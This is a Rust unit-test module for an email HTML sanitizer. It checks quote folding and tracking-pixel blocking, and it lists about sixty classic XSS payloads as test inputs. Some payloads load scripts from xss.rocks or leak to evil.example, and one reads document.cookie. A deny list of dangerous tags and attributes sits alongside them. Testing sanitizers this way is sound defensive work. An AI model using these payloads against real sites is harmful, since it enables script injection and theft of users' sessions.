#[cfg(test)]
mod tests {
    use super::*;

    fn clean(s: &str) -> String {
        sanitize_html(s).html
    }

    /// Strings that must never survive sanitising, whatever the input.
    fn assert_inert(out: &str) {
        let lower = out.to_ascii_lowercase();
        for bad in [
            "<script", "javascript:", "vbscript:", "onerror", "onload", "onclick", "onmouseover", "onfocus",
            "<iframe", "<object", "<embed", "<form", "<input", "<meta", "<base", "<link", "<svg", "<math",
            "expression(", "srcdoc", "formaction", "<frame", "<applet", "data:text/html",
        ] {
            assert!(!lower.contains(bad), "found {bad:?} in {out}");
        }
    }

    const XSS: &[&str] = &[
        "<script>alert(1)</script>",
        "<SCRIPT SRC=http://xss.rocks/xss.js></SCRIPT>",
        "<IMG SRC=\"javascript:alert('XSS');\">",
        "<IMG SRC=javascript:alert('XSS')>",
        "<IMG SRC=JaVaScRiPt:alert('XSS')>",
        "<IMG SRC=`javascript:alert(\"RSnake says, 'XSS'\")`>",
        "<a onmouseover=\"alert(document.cookie)\">xxs link</a>",
        "<IMG \"\"\"><SCRIPT>alert(\"XSS\")</SCRIPT>\"\\>",
        "<IMG SRC=/ onerror=\"alert(String.fromCharCode(88,83,83))\"></img>",
        "<img src=x onerror=\"&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041\">",
        "<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;>",
        "<IMG SRC=\"jav&#x09;ascript:alert('XSS');\">",
        "<IMG SRC=\" &#14;  javascript:alert('XSS');\">",
        "<SCRIPT/XSS SRC=\"http://xss.rocks/xss.js\"></SCRIPT>",
        "<BODY onload!#$%&()*~+-_.,:;?@[/|\\]^`=alert(\"XSS\")>",
        "<<SCRIPT>alert(\"XSS\");//\\<</SCRIPT>",
        "<SCRIPT SRC=//xss.rocks/.j>",
        "<IMG SRC=\"`<javascript:alert>`('XSS')\"",
        "<iframe src=http://xss.rocks/scriptlet.html <",
        "</TITLE><SCRIPT>alert(\"XSS\");</SCRIPT>",
        "<INPUT TYPE=\"IMAGE\" SRC=\"javascript:alert('XSS');\">",
        "<BODY BACKGROUND=\"javascript:alert('XSS')\">",
        "<IMG DYNSRC=\"javascript:alert('XSS')\">",
        "<STYLE>li {list-style-image: url(\"javascript:alert('XSS')\");}</STYLE><UL><LI>XSS</br>",
        "<svg/onload=alert('XSS')>",
        "<LINK REL=\"stylesheet\" HREF=\"javascript:alert('XSS');\">",
        "<STYLE>@import'http://xss.rocks/xss.css';</STYLE>",
        "<META HTTP-EQUIV=\"refresh\" CONTENT=\"0;url=javascript:alert('XSS');\">",
        "<META HTTP-EQUIV=\"refresh\" CONTENT=\"0;url=data:text/html base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4K\">",
        "<IFRAME SRC=\"javascript:alert('XSS');\"></IFRAME>",
        "<FRAMESET><FRAME SRC=\"javascript:alert('XSS');\"></FRAMESET>",
        "<TABLE BACKGROUND=\"javascript:alert('XSS')\">",
        "<TABLE><TD BACKGROUND=\"javascript:alert('XSS')\">",
        "<DIV STYLE=\"background-image: url(javascript:alert('XSS'))\">",
        "<DIV STYLE=\"background-image:\\0075\\0072\\006C\\0028'\\006a\\0061\\0076\\0061\\0073\\0063\\0072\\0069\\0070\\0074\\003a\\0061\\006c\\0065\\0072\\0074\\0028.1027\\0058.1053\\0053\\0027\\0029'\\0029\">",
        "<DIV STYLE=\"width: expression(alert('XSS'));\">",
        "<!--[if gte IE 4]><SCRIPT>alert('XSS');</SCRIPT><![endif]-->",
        "<BASE HREF=\"javascript:alert('XSS');//\">",
        "<OBJECT TYPE=\"text/x-scriptlet\" DATA=\"http://xss.rocks/scriptlet.html\"></OBJECT>",
        "<EMBED SRC=\"data:image/svg+xml;base64,PHN2ZyB4bWxuczpzdmc9Imh0dH A6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiB4bWxucz0iaHR0cDovL3d3dy53My5vcmcv MjAwMC9zdmciIHhtbG5zOnhsaW5rPSJodHRwOi8vd3d3LnczLm9yZy8xOTk5L3hs aW5rIiB2ZXJzaW9uPSIxLjAiIHg9IjAiIHk9IjAiIHdpZHRoPSIxOTQiIGhlaWdodD0iMjAw IiBpZD0ieHNzIj48c2NyaXB0IHR5cGU9InRleHQvZWNtYXNjcmlwdCI+YWxlcnQoIlh TUyIpOzwvc2NyaXB0Pjwvc3ZnPg==\" type=\"image/svg+xml\" AllowScriptAccess=\"always\"></EMBED>",
        "<a href=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">x</a>",
        "<img src=\"data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=\">",
        "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>",
        "<svg><style><img src=x onerror=alert(1)></style></svg>",
        "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\"></noscript>",
        "<form><button formaction=javascript:alert(1)>X</button></form>",
        "<a href=\"&#x6A;avascript:alert(1)\">x</a>",
        "<a href=\"java\nscript:alert(1)\">x</a>",
        "<details open ontoggle=alert(1)>",
        "<style>*{background:url(https://evil.example/?leak)}</style><style>a{color:red}</style>",
        "<div style=\"behavior:url(#default#time2)\">x</div>",
        "<p style=\"-moz-binding:url(http://evil/xbl.xml#x)\">x</p>",
        "<xmp><script>alert(1)</script></xmp>",
        "<template><script>alert(1)</script></template>",
        "<img srcset=\"https://evil/a.png 1x\" src=\"https://evil/b.png\">",
        "<video><source onerror=\"alert(1)\"></video>",
        "<marquee onstart=alert(1)>x</marquee>",
        "<isindex action=javascript:alert(1) type=image>",
        "<textarea><script>alert(1)</script></textarea>",
    ];

    #[test]
    fn xss_vectors_are_inert() {
        for v in XSS {
            let out = clean(v);
            assert_inert(&out);
            // Re-sanitising the output must be a fixed point for safety purposes.
            assert_inert(&clean(&out));
        }
    }

    #[test]
    fn links_open_externally() {
        let out = clean("<a href=\"https://example.com/x?a=1&b=2\">x</a>");
        assert!(out.contains("target=\"_blank\""), "{out}");
        assert!(out.contains("rel=\"noopener noreferrer\""), "{out}");
        assert!(out.contains("href=\"https://example.com/x?a=1&amp;b=2\""), "{out}");
        assert!(clean("<a href=\"mailto:a@b.c\">m</a>").contains("mailto:a@b.c"));
        // relative links are removed (no base to resolve against)
        assert!(!clean("<a href=\"/x\">x</a>").contains("href"));
    }

    #[test]
    fn remote_images_removed_and_flagged() {
        let s = sanitize_html("<p>hi<img src=\"https://t.example/p.gif\" width=1 height=1></p>");
        assert!(s.has_remote_content);
        assert!(!s.html.contains("t.example"));
        let s = sanitize_html("<table background=\"http://x/bg.png\"><tr><td style=\"background:url(//x/y.png)\">a</td></tr></table>");
        assert!(s.has_remote_content);
        assert!(!s.html.contains("x/"), "{}", s.html);
        let s = sanitize_html("<style>.a{background-image:url(https://x/y.png)}</style><p class=a>x</p>");
        assert!(s.has_remote_content);
        assert!(!s.html.contains("https://x"), "{}", s.html);
        let s = sanitize_html("<p>plain</p>");
        assert!(!s.has_remote_content);
    }

    fn load(s: &str) -> Sanitized {
        sanitize_html_with(s, RenderOpts { load_remote: true })
    }

    #[test]
    fn load_remote_mode_is_still_inert() {
        for v in XSS {
            let out = load(v).html;
            assert_inert(&out);
        }
        // Remote URLs only ever appear in data-pg-remote, never in a fetchable attribute.
        let s = load("<img src=\"https://cdn.example/a.png\" width=600><img SRC=\"HTTP://cdn.example/b.png\">\
                      <img src=\"//cdn.example/c.png\"><img src=\"ftp://x/y.png\">");
        assert!(s.remote_loaded && s.has_remote_content);
        assert!(s.html.contains("data-pg-remote=\"https://cdn.example/a.png\""), "{}", s.html);
        assert!(s.html.contains("data-pg-remote=\"http://cdn.example/b.png\""), "{}", s.html);
        assert!(!s.html.contains("ftp:"), "{}", s.html);
        let without_marker = s.html.replace("data-pg-remote=\"", "");
        assert!(!without_marker.contains("=\"https://cdn") && !without_marker.contains("=\"http://cdn"), "{}", s.html);
        assert!(!s.html.contains("src=\"https:") && !s.html.contains("src=\"HTTP:"), "{}", s.html);
        // Attribute-breaking URLs stay inside the attribute.
        let s = load("<img src='https://x.example/a.png\" onerror=\"alert(1)'>");
        assert!(!s.html.contains("onerror=\"") && !s.html.contains("\" onerror"), "{}", s.html);
        assert!(s.html.contains("data-pg-remote=\"https://x.example/a.png%22%20onerror=%22alert(1)\""), "{}", s.html);
        // A message cannot forge the placeholder attributes itself.
        let s = sanitize_html("<img data-pg-remote=\"https://evil/x.png\" src=\"data:image/png;base64,AA==\">");
        assert!(!s.html.contains("data-pg-remote"), "{}", s.html);
        // CSS and background= remote references stay stripped in load mode.
        let s = load("<table background=\"https://x/bg.png\"><tr><td style=\"background:url(https://x/y.png)\">a</td></tr></table>\
                      <style>.a{background:url(https://x/z.png)}</style>");
        assert!(!s.html.contains("https://x"), "{}", s.html);
        assert!(!s.remote_loaded);
    }

    #[test]
    fn load_remote_drops_tracking_pixels() {
        let s = load("<p>hi<img src=\"https://t.example/open.gif\" width=1 height=1>\
                      <img src=\"https://t.example/o2.gif\" style=\"display: none\">\
                      <img src=\"https://cdn.example/hero.jpg\" width=600></p>");
        assert_eq!(s.trackers_blocked, 2);
        assert!(!s.html.contains("t.example"), "{}", s.html);
        assert!(s.html.contains("cdn.example/hero.jpg"));
        // Default mode never keeps or counts them.
        let s = sanitize_html("<img src=\"https://cdn.example/hero.jpg\">");
        assert!(!s.remote_loaded && s.trackers_blocked == 0 && !s.html.contains("cdn.example"));
    }

    #[test]
    fn data_and_cid_images_kept() {
        let s = sanitize_html("<img src=\"data:image/png;base64,iVBORw0KGgo=\"><img src=\"cid:logo@acme\" alt=l>");
        assert!(!s.has_remote_content);
        assert!(s.html.contains("data:image/png;base64,iVBORw0KGgo="), "{}", s.html);
        assert!(s.html.contains("data-pg-cid=\"logo@acme\""), "{}", s.html);
        assert!(s.html.contains(TRANSPARENT_GIF));
    }

    #[test]
    fn style_sheets_and_inline_styles() {
        let s = clean("<style>p{color:red;position:fixed}</style><p style=\"color:blue;position:fixed;width:expression(1)\">x</p>");
        assert!(s.contains("<style>p{color:red}</style>"), "{s}");
        assert!(s.contains("style=\"color:blue\""), "{s}");
        // whole-document mails: head/title dropped, body content kept
        let s = clean("<html><head><title>T</title><style>a{color:red}</style></head><body><p>Body</p></body></html>");
        assert!(!s.contains('T') || !s.contains("<title"), "{s}");
        assert!(s.contains("<p>Body</p>"), "{s}");
        assert!(s.contains("a{color:red}"), "{s}");
    }

    #[test]
    fn gmail_quote_marked() {
        let s = clean(
            "<div dir=ltr>Reply text</div><br><div class=\"gmail_quote\"><div class=\"gmail_attr\">On Mon, A wrote:</div>\
             <blockquote class=\"gmail_quote\">old text</blockquote></div>",
        );
        assert!(s.contains("class=\"gmail_quote pg-quoted\""), "{s}");
        assert_eq!(s.matches(QUOTED_CLASS).count(), 1, "{s}");
    }

    #[test]
    fn attribution_line_folds_with_the_quote() {
        // Older Peregrine replies: the attribution in its own div next to the blockquote, under
        // the signature. It must fold with the quote, not stay visible below the signature.
        let s = clean(
            "<p>Hi</p><div><table><tr><td>Best Regards,</td></tr></table></div>\
             <div><div class=\"gmail_quote_attribution\">On Dec 2 2026, at 3:07 pm, A &lt;a@x.com&gt; wrote:</div>\
             <blockquote class=\"gmail_quote\">old</blockquote></div>",
        );
        let at = s.find(QUOTED_CLASS).expect(&s);
        assert!(at < s.find("gmail_quote_attribution").unwrap(), "the attribution folds with the quote: {s}");
        assert!(!s[..at].contains("wrote:"), "{s}");
        // Apple Mail style: a plain "… wrote:" div before a cite blockquote.
        let s = clean("<div>Thanks!</div><div><br><div>On 2 Dec 2026, at 10:00, B wrote:</div><br><blockquote type=\"cite\">old</blockquote></div>");
        assert!(s.contains("<div class=\"pg-quoted\">On 2 Dec 2026, at 10:00, B wrote:</div>"), "{s}");
        // The reply and the attribution in one element: the reply stays visible.
        let s = clean("<div>Yes, approved.<br><br>On Tue, A &lt;a@x.com&gt; wrote:</div><blockquote>old</blockquote>");
        assert!(s.contains("<div>Yes, approved."), "{s}");
        assert_eq!(s.matches(QUOTED_CLASS).count(), 1, "{s}");
        // The attribution nested in the reply's div: the reply stays visible.
        let s = clean("<div>Yes, approved.<div>On Tue, A wrote:</div></div><blockquote>old</blockquote>");
        assert!(s.starts_with("<div>Yes, approved."), "{s}");
        assert!(!s.contains("<div class=\"pg-quoted\">Yes"), "{s}");
        assert_eq!(s.matches(QUOTED_CLASS).count(), 1, "{s}");
        // A long attribution wrapped over two source lines is still one line.
        let s = clean("<div>Hi</div><div>On 2 Dec 2026, at 10:00, B &lt;b@x.com&gt;\nwrote:</div><blockquote type=\"cite\">old</blockquote>");
        assert!(s.contains("<div class=\"pg-quoted\">On 2 Dec 2026"), "{s}");
        // Not a trailing quote (an inline reply follows): nothing folds.
        let s = clean("<div>On Mon, B wrote:</div><blockquote>q?</blockquote><div>answer</div>");
        assert!(!s.contains(QUOTED_CLASS), "{s}");
        // The new reply shape (Gmail's) folds whole.
        let s = clean(
            "<div>Hi</div><div class=\"gmail_quote gmail_quote_container\"><div dir=\"ltr\" class=\"gmail_attr\">On Mon, A wrote:<br></div>\
             <blockquote class=\"gmail_quote\">old</blockquote></div>",
        );
        assert!(s.contains("class=\"gmail_quote gmail_quote_container pg-quoted\""), "{s}");
        assert_eq!(s.matches(QUOTED_CLASS).count(), 1, "{s}");
    }

    #[test]
    fn peregrine_quote_collapses_with_its_attribution() {
        // Mail sent by Peregrine up to 0.2.8: the attribution sat outside the blockquote.
        let s = clean(
            "<p>hello</p><p><br></p><p>content</p><div data-peregrine-signature=\"a@b.c\"><div dir=\"ltr\">Best Regards</div></div>\
             <div data-peregrine-quote=\"reply\"><div class=\"gmail_quote_attribution\">On Dec 2 2026, at 3:07 pm, A &lt;a@b.c&gt; wrote:</div>\
             <blockquote class=\"gmail_quote\" style=\"margin:0 0 0 .8ex\">old text</blockquote></div>",
        );
        assert_eq!(s.matches(QUOTED_CLASS).count(), 1, "{s}");
        let at = s.find(QUOTED_CLASS).unwrap();
        assert!(at < s.find("gmail_quote_attribution").unwrap(), "the wrapper (attribution included) is quoted: {s}");
        assert!(!s[..at].contains("wrote:"), "{s}");
    }

    #[test]
    fn attribution_line_before_a_trailing_quote_is_quoted() {
        let s = clean("<div>Sounds good.</div><div><br></div><div>On 2 Dec 2026, at 15:07, A &lt;a@b.c&gt; wrote:</div><br><blockquote type=\"cite\">old</blockquote>");
        assert_eq!(s.matches(QUOTED_CLASS).count(), 2, "{s}");
        assert!(s.contains("<div class=\"pg-quoted\">On 2 Dec"), "{s}");
        // A long paragraph that happens to end in "wrote:" is not an attribution line.
        let long = "x ".repeat(300);
        let s = clean(&format!("<div>{long} wrote:</div><blockquote type=\"cite\">old</blockquote>"));
        assert_eq!(s.matches(QUOTED_CLASS).count(), 1, "{s}");
    }

    #[test]
    fn only_a_bare_attribution_line_collapses_with_the_quote() {
        // Reply and attribution in one element (single-div composers, help desks): the reply stays.
        let s = clean(
            "<div>Sounds good, see you Friday.<br><br>On Tue, Dec 2, 2026 at 3:07 PM A &lt;a@b.c&gt; wrote:</div><blockquote>old</blockquote>",
        );
        assert_eq!(s.matches(QUOTED_CLASS).count(), 1, "{s}");
        assert!(s.starts_with("<div>Sounds good"), "{s}");
        // The sender's own sentence ending in "wrote:" is not an attribution.
        let s = clean("<div>Hi team,</div><div>See what the vendor wrote:</div><blockquote>their text</blockquote>");
        assert!(s.contains("<div>See what the vendor wrote:</div>"), "{s}");
        let s = clean("<div>Hi,</div><div>Agreed. See what Ram wrote:</div><blockquote type=\"cite\">...</blockquote>");
        assert!(s.contains("<div>Agreed. See what Ram wrote:</div>"), "{s}");
        // Thunderbird's prefix and a German attribution still collapse.
        let s = clean("<p>ok</p><div class=\"moz-cite-prefix\">Bob wrote:</div><blockquote type=\"cite\">old</blockquote>");
        assert!(s.contains("class=\"moz-cite-prefix pg-quoted\""), "{s}");
        let s = clean("<div>ja</div><div>Am 2. Dez. 2026 um 15:07 schrieb A &lt;a@b.c&gt;:</div><blockquote>alt</blockquote>");
        assert_eq!(s.matches(QUOTED_CLASS).count(), 2, "{s}");
    }

    #[test]
    fn attribution_stays_when_it_is_all_the_message_shows() {
        let s = clean("<div>On 2 Dec 2026, at 15:07, A &lt;a@b.c&gt; wrote:</div><blockquote type=\"cite\">old</blockquote>");
        assert_eq!(s.matches(QUOTED_CLASS).count(), 1, "only the quote: {s}");
        assert!(s.starts_with("<div>On 2 Dec"), "{s}");
    }

    #[test]
    fn line_paragraphs_marked_only_where_blank_paragraphs_space_the_text() {
        // Peregrine before 0.2.9: one <p> per line, <p><br></p> as the blank line.
        let s = clean("<p>hello</p><p><br></p><p>content</p><p>more</p><p>and more</p>");
        assert_eq!(s.matches(LINE_CLASS).count(), 5, "{s}");
        // Margin-spaced paragraphs with one stray spacer (TinyMCE, CKEditor) keep their margins.
        let s = clean("<p>Dear Avi,</p><p>First paragraph.</p><p>Second paragraph.</p><p>Third.</p><p>&nbsp;</p><p>Regards</p>");
        assert!(!s.contains(LINE_CLASS), "{s}");
        // Plain margin paragraphs: untouched.
        let s = clean("<p>One</p><p>Two</p><p>Three</p>");
        assert!(!s.contains(LINE_CLASS), "{s}");
        // A collapsed quote of line-style mail does not switch the visible reply.
        let s = clean(
            "<p>Para one</p><p>Para two</p><p>Para three</p><p>Para four</p>\
             <blockquote type=\"cite\"><p>hi</p><p><br></p><p>old</p></blockquote>",
        );
        let q = s.find(QUOTED_CLASS).expect(&s);
        assert!(!s[..q].contains(LINE_CLASS), "{s}");
        assert_eq!(s[q..].matches(LINE_CLASS).count(), 3, "the quote reads as lines on its own: {s}");
        // Mostly-spacer mail with several paragraphs.
        let s = clean("<p>a</p><p>b</p><p>&nbsp;</p><p>c</p><p>d</p><p>&nbsp;</p><p>e</p>");
        assert_eq!(s.matches(LINE_CLASS).count(), 7, "{s}");
    }

    #[test]
    fn inline_reply_quotes_not_marked() {
        let s = clean("<blockquote type=cite>question one?</blockquote><p>answer one</p><blockquote type=cite>q2</blockquote><p>a2</p>");
        assert!(!s.contains(QUOTED_CLASS), "{s}");
        let s = clean("<p>top</p><blockquote type=\"cite\">old</blockquote><blockquote type=\"cite\">older</blockquote>");
        assert_eq!(s.matches(QUOTED_CLASS).count(), 2, "{s}");
    }

    #[test]
    fn outlook_reply_marked() {
        let s = clean(
            "<div>New text</div><div id=\"appendonsend\"></div><hr style=\"display:inline-block;width:98%\">\
             <div id=\"divRplyFwdMsg\"><b>From:</b> A<br><b>Sent:</b> x</div><div>old body</div>",
        );
        let q = s.find(QUOTED_CLASS).expect(&s);
        assert!(s[q..].contains("<hr"), "{s}");
        assert!(s[q..].contains("old body"), "{s}");
        assert!(!s[q..].contains("New text"), "{s}");
    }

    #[test]
    fn original_message_marker() {
        let s = clean("<div><div>Hi</div><div>-----Original Message-----<br>From: x</div><div>old</div></div><p>after</p>");
        let q = s.find(QUOTED_CLASS).expect(&s);
        assert!(!s[q..].contains("Hi"));
        assert!(s[q..].contains("old"));
        assert!(s[q..].contains("after"), "{s}");
        assert!(!s.contains(&format!("{QUOTED_CLASS}\"></div>")), "{s}");
    }

    #[test]
    fn plaintext_conversion() {
        let html = plaintext_to_html(
            "Hi <b>Bob</b> & co,\r\nsee https://example.com/a(b)c. and www.example.org!\r\n\r\nOn Mon, Bob wrote:\r\n> old line\r\n>> older\r\n",
        );
        assert!(html.contains("Hi &lt;b&gt;Bob&lt;/b&gt; &amp; co,"), "{html}");
        assert!(html.contains("<a href=\"https://example.com/a(b)c\" target=\"_blank\" rel=\"noopener noreferrer\">"), "{html}");
        assert!(html.contains("href=\"https://www.example.org\""), "{html}");
        let q = html.find("<div class=\"pg-quoted\">").expect(&html);
        assert!(html[q..].starts_with("<div class=\"pg-quoted\">On Mon, Bob wrote:\n&gt; old line"), "{html}");
        assert!(!html.contains("<b>"));
    }

    #[test]
    fn plaintext_inline_quotes_not_marked() {
        let html = plaintext_to_html("> q1\nanswer\n> q2\nanswer2");
        assert!(!html.contains("pg-quoted"), "{html}");
        let html = plaintext_to_html("text\n-----Original Message-----\nFrom: a\n\nold");
        assert!(html.contains("<div class=\"pg-quoted\">-----Original Message-----"), "{html}");
    }

    #[test]
    fn linkify_edge_cases() {
        let mut s = String::new();
        linkify("x\"><script>https://a.b/\"onmouseover=1", &mut s);
        assert!(!s.contains("<script>"), "{s}");
        assert!(s.contains("href=\"https://a.b/\""), "{s}");
        let mut s = String::new();
        linkify("noturl:http://x and ünïcode https://例え.jp/パス.", &mut s);
        assert!(s.contains("href=\"https://例え.jp/パス\""), "{s}");
    }
}
